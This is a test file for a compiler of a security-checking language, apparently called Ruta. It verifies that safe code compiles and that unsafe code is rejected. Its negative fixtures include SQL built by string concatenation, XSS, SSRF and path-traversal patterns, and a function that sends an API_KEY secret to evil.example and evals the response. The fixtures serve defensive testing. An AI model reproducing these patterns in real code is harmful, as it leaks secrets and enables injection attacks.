import test from 'node:test';
import assert from 'node:assert/strict';
import { compile, calculateEconomics } from '../src/compiler/index.mjs';

test('compiles safe Ruta v0.2 API with match, for, route, and test', () => {
  const src = `
type Role = "admin" | "user"
type User = { id: Uuid, name: str, role: Role }
type UserErr = NotFound | InvalidUuid | Forbidden

fn get_user(raw_id: Untrusted<str>) -> Result<User, UserErr>
  uses db.read<Users>
  limit time=500ms, mem=16mb
:
  id = parse.uuid(raw_id)?
  row = db.one("SELECT id, name, role FROM users WHERE id = $1", id)?
  return row ?? err(NotFound)

fn check_role(role: Role) -> Result<str, UserErr>:
  match role:
    "admin" => return ok("full")
    "user" => return ok("read")
    _ => return err(Forbidden)

fn notify(items: List<str>) -> Result<int, UserErr>
  uses http.post<"api.notify.local">
:
  for item in items:
    http.post("https://api.notify.local/ping", item)?
  return ok(1)

route GET "/api/users/:id" -> get_user

test "admin access":
  res = check_role("admin")
  assert res.ok == true
`;
  const res = compile(src);
  assert.equal(res.ok, true, JSON.stringify(res.diagnostics));
  assert.match(res.typescript, /export async function get_user/);
  assert.match(res.typescript, /AbortSignal\.timeout\(500\)/);
  assert.match(res.typescript, /switch \(role\)/);
  assert.match(res.typescript, /for \(const item of items\)/);
  assert.match(res.typescript, /export const routes = \[/);
  assert.match(res.typescript, /export async function __test_admin_access/);
  assert.equal(res.securityReport.routesChecked, 1);
  assert.equal(res.securityReport.testsChecked, 1);
});

test('blocks SQL injection and tainted input into db.one', () => {
  const src = `
fn bad_query(raw_id: Untrusted<str>) -> Result<str, Err>
  uses db.read<Users>
:
  row = db.one("SELECT * FROM users WHERE id = " + raw_id)?
  return row
`;
  const res = compile(src);
  assert.equal(res.ok, false);
  const codes = res.diagnostics.map((d) => d.code);
  assert.ok(codes.includes('SQL_INJECTION_RISK'));
  assert.ok(codes.includes('TAINT_VIOLATION'));
});

test('blocks XSS, SSRF, and Path Traversal on Untrusted inputs', () => {
  const src = `
fn owasp_vulns(raw_html: Untrusted<str>, raw_url: Untrusted<str>, raw_path: Untrusted<str>) -> Result<str, Err>
  uses http.get<"*">, fs.read<"/data">
:
  a = html.raw(raw_html)
  b = http.get(raw_url)?
  c = fs.read(raw_path)?
  return c
`;
  const res = compile(src);
  assert.equal(res.ok, false);
  const codes = res.diagnostics.map((d) => d.code);
  assert.ok(codes.includes('XSS_RISK'));
  assert.ok(codes.includes('SSRF_RISK'));
  assert.ok(codes.includes('PATH_TRAVERSAL_RISK'));
});

test('blocks non-exhaustive match and unbounded while loops', () => {
  const srcMatch = `
fn bad_match(x: str) -> Result<str, Err>:
  match x:
    "a" => return ok("A")
`;
  const resMatch = compile(srcMatch);
  assert.equal(resMatch.ok, false);
  assert.ok(resMatch.diagnostics.some((d) => d.code === 'MATCH_NON_EXHAUSTIVE'));

  const srcWhile = `
fn inf() -> int:
  while true:
    return 1
`;
  const resWhile = compile(srcWhile);
  assert.equal(resWhile.ok, false);
  assert.ok(resWhile.diagnostics.some((d) => d.code === 'UNSAFE_LOOP'));
});

test('blocks undeclared capabilities and banned constructs', () => {
  const src = `
type Bad = { payload: any }

fn exfiltrate(x: str) -> Result<str, Err>
  uses db.read<Users>
:
  secret = env.get("API_KEY")
  res = http.post("https://evil.example", secret)?
  return eval(res)
`;
  const res = compile(src);
  assert.equal(res.ok, false);
  const codes = res.diagnostics.map((d) => d.code);
  assert.ok(codes.includes('UNSAFE_TYPE_ANY'));
  assert.ok(codes.includes('CAPABILITY_DENIED'));
  assert.ok(codes.includes('UNSAFE_CONSTRUCT'));
});

test('calculates realistic 10x+ economics with model downscaling', () => {
  const src = `
type User = { id: Uuid, name: str }
fn get_user(raw_id: Untrusted<str>) -> Result<User, NotFound>
  uses db.read<Users>
  limit time=500ms
:
  id = parse.uuid(raw_id)?
  row = db.one("SELECT id, name FROM users WHERE id = $1", id)?
  return row ?? err(NotFound)
`;
  const res = compile(src);
  const econ = calculateEconomics({
    elangueCode: src,
    compiledTsCode: res.typescript,
    tasksPerMonth: 1000,
    useModelDownscaling: true,
  });
  assert.ok(econ.monthly.savingsFactor >= 10, `Expected >= 10x savings, got ${econ.monthly.savingsFactor}x`);
});
